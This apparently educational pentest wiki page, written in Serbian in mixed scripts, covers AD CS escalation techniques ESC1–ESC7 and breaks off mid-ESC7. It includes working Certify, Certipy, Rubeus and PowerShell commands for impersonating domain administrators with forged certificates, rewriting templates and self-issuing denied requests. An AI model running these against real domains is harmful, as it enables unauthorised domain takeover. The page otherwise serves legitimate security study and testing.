# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Ескалација домена AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Ово је сажетак одељака о техникама ескалације из објава:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Погрешно конфигурисани предлошци сертификата — ESC1

### <span class="translation-source-anchor" id="explanation"></span>Објашњење

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Објашњење погрешно конфигурисаних предложака сертификата — ESC1

- **Ентерпрајз CA додељује права уписа корисницима са ниским привилегијама.**
- **Одобрење менаџера није потребно.**
- **Потписи овлашћених лица нису потребни.**
- **Дескриптори безбедности на предлошцима сертификата имају превише дозвола, што корисницима са ниским привилегијама омогућава да добију права уписа.**
- **Предлошци сертификата су конфигурисани тако да дефинишу EKU-ове који омогућавају аутентификацију:**
  - Укључени су идентификатори проширене употребе кључа (EKU), као што су аутентификација клијента (OID 1.3.6.1.5.5.7.3.2), PKINIT аутентификација клијента (1.3.6.1.5.2.3.4), пријава паметном картицом (OID 1.3.6.1.4.1.311.20.2.2), било која намена (OID 2.5.29.37.0) или без EKU-а (SubCA).
- **Предложак дозвољава подносиоцима захтева да у захтев за потписивање сертификата (CSR) укључе subjectAltName:**
  - Active Directory (AD) даје предност вредности subjectAltName (SAN) у сертификату приликом провере идентитета, ако је присутна. То значи да се навођењем SAN-а у CSR-у може затражити сертификат за лажно представљање било ког корисника (нпр. администратора домена). Да ли подносилац захтева може да наведе SAN одређује се у AD објекту предлошка сертификата својством `mspki-certificate-name-flag`. Ово својство је битмаска, а присуство заставице `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` дозвољава подносиоцу захтева да наведе SAN.

> [!CAUTION]
> Ова подешавања указују на могући ESC1 предложак, али не и на довршен пут за лажно представљање. Проверите да ли циљни главни налог може да се упише на CA-у који објављује предложак, да ли је упис на CA дозвољен и да ли издати сертификат испуњава правила строгог мапирања SID-а на крајњој тачки за аутентификацију. Ажурирани KDC-ови могу да одбију тражени UPN ако се SID сертификата не подудара са циљним SID-ом; погледајте [Microsoft-ове смернице за мапирање сертификата](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Права уписа додељена групи **Domain Computers** могу да омогуће да припремљени идентитет рачунара испуњава услове чак и када првобитни корисник не може да се упише. Процените права главног налога рачунара засебно. Пре подношења захтева проверите `msPKI-Minimal-Key-Size`: предложак који захтева RSA кључеве од 4096 бита одбиће подразумевани кључ клијента од 2048 бита. SID наведен у захтеву може да реши неслагање SID-ова само ако CA и KDC прихвате добијени сертификат и мапирање; ни заставице предлошка ни ACE за упис сами по себи то не доказују.

Ова функција се понекад омогућава ради подршке динамичком генерисању HTTPS или хост сертификата од стране производа или услуга за примену, или услед недовољног разумевања.

Zapaženo je da kreiranje sertifikata pomoću ove opcije pokreće upozorenje, što se ne dešava kada se postojeći predložak sertifikata (kao što je predložak `WebServer`, koji ima omogućenu opciju `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) duplira, a zatim izmeni tako da obuhvata OID za autentifikaciju.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Злоупотреба

Da biste **pronašli ranjive predloške sertifikata** , možete pokrenuti:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Da biste **iskoristili ovu ranjivost za lažno predstavljanje administratora** , možete pokrenuti:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Zatim možete da konvertujete generisani **sertifikat u format `.pfx`** i ponovo ga upotrebite za **autentifikaciju pomoću alata Rubeus ili certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Windows binarne datoteke „Certreq.exe“ i „Certutil.exe“ mogu da se koriste za generisanje PFX datoteke: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Predloške sertifikata u konfiguracionoj šemi AD šume, konkretno one za koje nije potrebno odobrenje ili potpisi, a imaju EKU za autentifikaciju klijenta ili prijavljivanje pametnom karticom, i imaju omogućenu zastavicu `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, možete nabrojati pokretanjem sledećeg LDAP upita:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Pogrešno konfigurisani predlošci sertifikata – ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Objašnjenje

Drugi scenario zloupotrebe predstavlja varijaciju prvog:

1. Enterprise CA dodeljuje prava za upis korisnicima sa niskim privilegijama.
2. Zahtev za odobrenje rukovodioca je onemogućen.
3. Izostavljen je zahtev za ovlašćene potpise.
4. Previše permisivan deskriptor bezbednosti na predlošku sertifikata daje korisnicima sa niskim privilegijama prava za upis sertifikata.
5. **Predložak sertifikata je definisan tako da obuhvata EKU Any Purpose ili da nema EKU.**

**EKU Any Purpose** omogućava napadaču da pribavi sertifikat za **bilo koju namenu**, uključujući autentifikaciju klijenta, autentifikaciju servera, potpisivanje koda itd. Za iskorišćavanje ovog scenarija može se primeniti ista **tehnika koja se koristi za ESC3** .

Sertifikati **bez EKU-ova**, koji služe kao sertifikati podređenog CA-a, mogu se iskoristiti za **bilo koju namenu** , a mogu se **koristiti i za potpisivanje novih sertifikata**. Zato bi napadač mogao da navede proizvoljne EKU-ove ili polja u novim sertifikatima koristeći sertifikat podređenog CA-a.

Međutim, novi sertifikati kreirani za **autentifikaciju domena** neće funkcionisati ako objekt **`NTAuthCertificates`** ne smatra podređeni CA pouzdanim, što je podrazumevana postavka. Ipak, napadač i dalje može da kreira **nove sertifikate sa bilo kojim EKU-om** i proizvoljnim vrednostima sertifikata. Oni bi mogli da budu **zloupotrebljeni** u širokom spektru namena (npr. za potpisivanje koda, autentifikaciju servera itd.) i mogli bi značajno da utiču na druge aplikacije u mreži, kao što su SAML, AD FS ili IPSec.<sup>[[6]](#references)</sup>

Da biste nabrojali predloške koji odgovaraju ovom scenariju u konfiguracionoj šemi AD šume, možete pokrenuti sledeći LDAP upit:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Pogrešno konfigurisani predlošci agenta za upis – ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Objašnjenje

Ovaj scenario je sličan prvom i drugom, ali uključuje **zloupotrebu** **drugog EKU-a** (Certificate Request Agent) i **dva različita šablona** (zato ima dva skupa zahteva),

**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), poznat kao **Enrollment Agent** u Microsoftovoj dokumentaciji, omogućava principalu da **zatraži izdavanje** **sertifikata** **u ime drugog korisnika**.

**„Enrollment agent“** zatraži izdavanje takvog **šablonskog** sertifikata i koristi dobijeni **sertifikat da supotpiše CSR u ime drugog korisnika**. Zatim **šalje** **supotpisani CSR** CA-u, upisujući se pomoću **šablona** koji **dozvoljava „upis u ime drugog korisnika“**, a CA odgovara **sertifikatom koji pripada „drugom“ korisniku**.<sup>[[6]](#references)</sup>

**Zahtevi 1:**

- Enterprise CA dodeljuje pravo na upis korisnicima sa niskim privilegijama.
- Izostavljen je zahtev za odobrenje rukovodioca.
- Nije potrebno imati ovlašćene potpise.
- Bezbednosni deskriptor šablona sertifikata previše je permisivan i dodeljuje pravo na upis korisnicima sa niskim privilegijama.
- Šablon sertifikata uključuje EKU Certificate Request Agent, što omogućava podnošenje zahteva za druge šablone sertifikata u ime drugih principala.

**Zahtevi 2:**

- Enterprise CA dodeljuje pravo na upis korisnicima sa niskim privilegijama.
- Odobrenje rukovodioca se zaobilazi.
- Ciljni šablon verzije 1 može da prihvati enrollment agenta bez novijih, granularnih kontrola politike izdavanja; za verziju 2 ili noviju procenite zahteve za izdavanje u okviru politike primene i ovlašćene potpise, umesto da isključite šablon samo na osnovu njegove verzije.
- EKU definisan u šablonu sertifikata omogućava autentifikaciju na domenu.
- CA ne primenjuje ograničenja za enrollment agente.

Izabrani CA mora i da objavljuje ciljni šablon, dozvoljava ciljnom nalogu da zatraži izdavanje sertifikata i podržava predviđenu upotrebu za autentifikaciju na domenu. Proverite obavezne atribute subjekta/SAN-a na tom nalogu; na primer, šablon koji formira adresu e-pošte subjekta iz AD-a ne može da izda sertifikat za nalog bez obavezne vrednosti `mail`. Sam sertifikat agenta ne ispunjava ove uslove ciljnog šablona.

### <span class="translation-source-anchor" id="abuse-1"></span>Злоупотреба

Možete koristiti [**Certify**](https://github.com/GhostPack/Certify) ili [**Certipy**](https://github.com/ly4k/Certipy) za zloupotrebu ovog scenarija:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Enterprise CA može da ograniči **korisnike** kojima je dozvoljeno da **dobiju** **sertifikat enrollment agenta**, šablone u kojima je **agentima** dozvoljeno da zatraže izdavanje sertifikata i **naloge** u čije ime enrollment agent može da postupa. To se postiže otvaranjem `certsrc.msc` **dodatka**, **desnim klikom na CA**, **klikom na „Svojstva“**, a zatim **prelaskom** na karticu „Enrollment Agents“.

Međutim, napominje se da je **podrazumevana** postavka za CA „**Ne ograničavaj agente za registraciju**“. Kada administratori omoguće ograničenje agenata za registraciju i podese ga na „Ograniči agente za registraciju“, podrazumevana konfiguracija ostaje izuzetno permisivna. Omogućava svim korisnicima (**Everyone** ) da se registruju u svim predlošcima kao bilo ko.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PowerShell PoC-ovi samo za Windows uz Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) demonstrira ESC1 i ESC2/ESC3 bez alata Certify ili Certipy. Njegove skripte prave izvoziv RSA ključ od 2048 bita pomoću COM API-ja `X509Enrollment`, sastavljaju PKCS#10 zahtev, pronalaze prvi `pKIEnrollmentService` putem LDAP-a, šalju zahtev preko `CertificateAuthority.Request`, instaliraju odgovor u `Cert:\CurrentUser\My` i izvoze PFX kodiran u Base64. Skripta za ESC1 dodaje SAN UPN koji je odabrao napadač (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, vrednost `0xb`), dok skripte za ESC2/ESC3 koriste prvi sertifikat za potpisivanje PKCS#7 zahteva u ime drugog lica.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Skripte ispisuju Base64 sadržaj datoteke **PFX**, koja sadrži privatni ključ, za direktnu upotrebu sa alatom Rubeus. Nemojte ga zameniti sa `[Convert]::ToBase64String($cert.RawData)`: `RawData` kodira samo javni sertifikat i ne može da potpiše PKINIT zahtev.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Kontrola pristupa ranjivom predlošku sertifikata — ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Objašnjenje**

**Bezbednosni deskriptor** na **predlošcima sertifikata** definiše **dozvole** koje određeni **principali u AD-u** imaju u vezi sa predloškom.

Ako **napadač** ima potrebne **dozvole** da **izmeni** **predložak** i **uvede** bilo koju **iskoristivu pogrešnu konfiguraciju** opisanu u **prethodnim odeljcima**, to može da omogući eskalaciju privilegija.

Značajne dozvole koje se primenjuju na predloške sertifikata uključuju:<sup>[[6]](#references)</sup>

- **Owner:** Dodeljuje podrazumevanu kontrolu nad objektom i omogućava izmenu svih atributa.
- **FullControl:** Omogućava potpunu kontrolu nad objektom, uključujući mogućnost izmene svih atributa.
- **WriteOwner:** Omogućava promenu vlasnika objekta u principala koji je pod kontrolom napadača.
- **WriteDacl:** Omogućava izmenu kontrola pristupa, čime napadač potencijalno može da dobije dozvolu FullControl.
- **WriteProperty:** Omogućava uređivanje bilo kog svojstva objekta.

Pregledajte i DACL kontejnera `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Primenljivi ACE `CreateChild` ograničen na klasu [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), ili široko postavljena potpuna kontrola, može da omogući kreiranje novog objekta predloška. [Microsoft navodi](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) da se ti objekti predložaka nalaze u kontejneru. Pre nego što zaključite da je kreiranje moguće, pregledajte podudarne ACE-ove za odbijanje i nasleđivanje. Kreirani predložak sam po sebi ne izdaje sertifikat: CA mora da ga objavi, principal koji podnosi zahtev mora imati pravo upisa, a sertifikat mora biti mapiran na željeni identitet na krajnjoj tački za autentifikaciju.

### <span class="translation-source-anchor" id="abuse-2"></span>Злоупотреба

Da biste pomoću alata Certify pronašli principale sa pravima za uređivanje predložaka i drugih PKI objekata, izvršite enumeraciju:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Primer eskalacije privilegija slične prethodnoj:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 je slučaj kada korisnik ima privilegije pisanja nad predloškom sertifikata. To se, na primer, može zloupotrebiti za prepisivanje konfiguracije predloška sertifikata i njegovo pretvaranje u predložak ranjiv na ESC1.

Predložak koji već dozvoljava upisivaču da navede predmet, ali služi samo za autentifikaciju servera, sam po sebi nije predložak za prijavljivanje korisnika. Uz efektivna prava upravljanja predloškom, napadač bi mogao da promeni njegove EKU-ove za autentifikaciju ili smernice za aplikacije pre podnošenja zahteva za sertifikat; [Microsoft dokumentuje svrhu EKU-a Smartcard Logon za prijavljivanje](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Proverite da li CA objavljuje izmenjeni predložak, da li podnosilac zahteva može da se upiše, da li su ispunjeni zahtevi za odobrenje/potpis i da li se izdati sertifikat mapira na željeni nalog. Konkretno, [zakrpljeni kontroleri domena u režimu Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) odbacuju sertifikate bez jakog mapiranja; dodavanje UPN-a ciljnog naloga u zahtev ne zaobilazi taj uslov.

Kao što se vidi u gornjem putu, samo `JOHNPC` ima ove privilegije, ali naš korisnik `JOHN` sada ima novu vezu `AddKeyCredentialLink` ka objektu `JOHNPC`. Pošto je ova tehnika povezana sa sertifikatima, implementirao sam i ovaj napad, poznat kao [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Evo kratkog prikaza komande `shadow auto` u alatu Certipy, kojom se pribavlja NT heš žrtve.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** može jednom komandom da prepiše konfiguraciju predloška sertifikata. **Podrazumevano**, Certipy će **prepisati** konfiguraciju tako da predložak postane **ranjiv na ESC1**. Možemo navesti i parametar **`-save-old` da sačuvamo staru konfiguraciju**, što će biti korisno za **vraćanje** konfiguracije nakon napada.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Ranjiva kontrola pristupa PKI objektima – ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Objašnjenje

Razgranata mreža međusobno povezanih odnosa zasnovanih na ACL-ovima, koja obuhvata i više objekata osim predložaka sertifikata i sertifikacionog autoriteta, može uticati na bezbednost celog sistema AD CS. Ovi objekti, koji mogu značajno uticati na bezbednost, obuhvataju:

- Računarski objekat AD-a CA servera, koji se može kompromitovati mehanizmima kao što su S4U2Self ili S4U2Proxy.
- RPC/DCOM server CA servera.
- Bilo koji podređeni AD objekat ili kontejner unutar određene putanje kontejnera `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Ova putanja obuhvata, između ostalog, kontejnere i objekte kao što su kontejner Certificate Templates, kontejner Certification Authorities, objekat NTAuthCertificates i kontejner Enrollment Services.

Bezbednost PKI sistema može biti ugrožena ako napadač sa niskim privilegijama uspe da preuzme kontrolu nad bilo kojom od ovih kritičnih komponenti.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Objašnjenje

Tema o kojoj se govori u [**objavi CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) takođe se bavi posledicama zastavice **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , kako ih je opisao Microsoft. Kada je ova konfiguracija aktivirana na sertifikacionom telu (CA), omogućava uključivanje **vrednosti koje definiše korisnik** u **alternativno ime subjekta** za **bilo koji zahtev**, uključujući i one sastavljene iz usluge Active Directory®. Shodno tome, ova mogućnost omogućava **uljezu** da se upiše putem **bilo kog predloška** podešenog za **autentifikaciju** domena — konkretno onih koji dozvoljavaju upis **neprivilegovanih** korisnika, poput standardnog predloška User. Tako se može pribaviti sertifikat koji uljezu omogućava da se autentifikuje kao administrator domena ili **bilo koji drugi aktivni entitet** unutar domena.<sup>[[9]](#references)</sup>

**Napomena**: Način dodavanja **alternativnih imena** u zahtev za potpisivanje sertifikata (CSR) pomoću argumenta `-attrib "SAN:"` u `certreq.exe` (koji se naziva „parovi ime-vrednost“) **razlikuje se** od strategije iskorišćavanja SAN-ova u ESC1. Razlika je u tome **kako se podaci o nalogu ugrađuju** — u atribut sertifikata, a ne u proširenje.

### <span class="translation-source-anchor" id="abuse-3"></span>Злоупотреба

Da bi proverile da li je ovo podešavanje aktivirano, organizacije mogu da upotrebe sledeću komandu sa `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Ova operacija u suštini koristi **udaljeni pristup registru**, pa je moguća i drugačija metoda:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Alatke kao što su [**Certify**](https://github.com/GhostPack/Certify) i [**Certipy**](https://github.com/ly4k/Certipy) mogu da otkriju ovu pogrešnu konfiguraciju i da je iskoriste:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Da biste izmenili ova podešavanja, ako imate **administratorska** prava na domenu ili ekvivalentna ovlašćenja, sledeću komandu možete da pokrenete sa bilo koje radne stanice:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Da biste onemogućili ovu konfiguraciju u svom okruženju, zastavicu možete ukloniti pomoću:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Nakon instaliranja bezbednosnih ažuriranja iz maja 2022, novizdati **sertifikati** sadržaće **bezbednosno proširenje** koje uključuje **svojstvo `objectSid` podnosioca zahteva**. Za ESC1 se ovaj SID dobija iz navedenog SAN-a. Međutim, kod **ESC6**, SID odgovara svojstvu **`objectSid` podnosioca zahteva**, a ne SAN-u.\
> Da bi se ESC6 iskoristio, sistem mora biti podložan napadu ESC10 (slaba mapiranja sertifikata), koji daje prednost **SAN-u u odnosu na novo bezbednosno proširenje**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Kontrola pristupa ranjivom sertifikacionom telu - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Napad 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Objašnjenje

Kontrolom pristupa sertifikacionom telu upravlja skup dozvola koje određuju radnje CA. Te dozvole možete da pregledate tako što otvorite `certsrv.msc`, kliknete desnim tasterom miša na CA, izaberete svojstva, a zatim otvorite karticu Bezbednost. Pored toga, dozvole možete da nabrojite pomoću modula PSPKI i komandi kao što je:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Ово пружа увид у примарна права, односно **`ManageCA`** и **`ManageCertificates`**, која одговарају улогама „администратор CA-а“ и „управљач сертификатима“.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Злоупотреба

Права **`ManageCA`** над сертификационим ауторитетом омогућавају главном субјекту да даљински мења поставке помоћу алатке PSPKI. То обухвата укључивање заставице **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , како би се омогућило навођење SAN-а у било ком шаблону, што је кључни аспект ескалације домена.

Овај поступак се може поједноставити коришћењем PSPKI-јеве команде **Enable-PolicyModuleFlag** , која омогућава измене без непосредног рада у графичком интерфејсу.

Поседовање права **`ManageCertificates`** омогућава одобравање захтева на чекању, чиме се ефикасно заобилази заштита „одобрење управљача CA сертификатима“.

Комбинација модула **Certify** и **PSPKI** може се користити за подношење захтева за сертификат, његово одобравање и преузимање:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Напад 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Објашњење

> [!WARNING]
> У **претходном нападу** , дозволе **`Manage CA`** коришћене су за **укључивање** заставице **EDITF_ATTRIBUTESUBJECTALTNAME2** ради извођења **ESC6 напада**, али то неће имати никаквог ефекта док се услуга CA-а (`CertSvc`) поново не покрене. Када корисник има право приступа `Manage CA`, дозвољено му је и да **поново покрене услугу**. Међутим, **то не значи да корисник може даљински да поново покрене услугу**. Поред тога, због безбедносних исправки из маја 2022, E**SC6 можда неће радити без додатних подешавања** у већини закрпљених окружења.

Зато је овде представљен други напад.

Perquisites:

- Само дозвола **`ManageCA`**
- Дозвола **`Manage Certificates`** (може се доделити из одељка **`ManageCA`**)
- Шаблон сертификата **`SubCA`** мора бити **омогућен** (може се омогућити из одељка **`ManageCA`**)

Техника се ослања на чињеницу да корисници са правом приступа `Manage CA` _и_ `Manage Certificates` могу да **издају сертификате по неуспелим захтевима**. Шаблон сертификата **`SubCA`** је **рањив на ESC1**, али **само администратори** могу да поднесу захтев за упис помоћу тог шаблона. Тако **корисник** може да **затражи** упис помоћу шаблона **`SubCA`** — што ће бити **одбијено** — али **управљач ће га затим накнадно издати**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Злоупотреба

Можете **себи да доделите право приступа `Manage Certificates`** тако што ћете додати свог корисника као новог овлашћеног службеника.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Шаблон **`SubCA`** може се **омогућити на CA-у** помоћу параметра `-enable-template`. Шаблон `SubCA` је подразумевано омогућен.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Ako smo ispunili preduslove za ovaj napad, možemo da počnemo **zahtevanjem sertifikata na osnovu predloška `SubCA`**.

**Ovaj zahtev će biti odbijen**, ali ćemo sačuvati privatni ključ i zabeležiti ID zahteva.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Uz naša ovlašćenja **`Manage CA` i `Manage Certificates`**, zatim možemo da **izdamo zahtev za odbijeni sertifikat** pomoću komande `ca` i parametra `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

I na kraju, možemo da **preuzmemo izdati sertifikat** pomoću komande `req` i parametra `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Napad 3 – Zloupotreba proširenja Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Objašnjenje

Pored klasičnih ESC7 zloupotreba (omogućavanja atributa EDITF ili odobravanja zahteva na čekanju), **Certify 2.0** otkrio je potpuno novu primitivu za koju je potrebna samo uloga *Manage Certificates* (poznata i kao **Certificate Manager / Officer**) na korporativnom CA-u.<sup>[[3]](#references)</sup>

RPC metod `ICertAdmin::SetExtension` može da izvrši svaki principal koji ima ovlašćenje *Manage Certificates*.  Iako su legitimni CA-ovi tradicionalno koristili ovaj metod za ažuriranje proširenja na zahtevima **na čekanju** , napadač može da ga zloupotrebi da bi **dodao *nestandardno* proširenje sertifikata** (na primer prilagođeni OID *Certificate Issuance Policy* , kao što je `1.1.1.1`) zahtevu koji čeka na odobrenje.

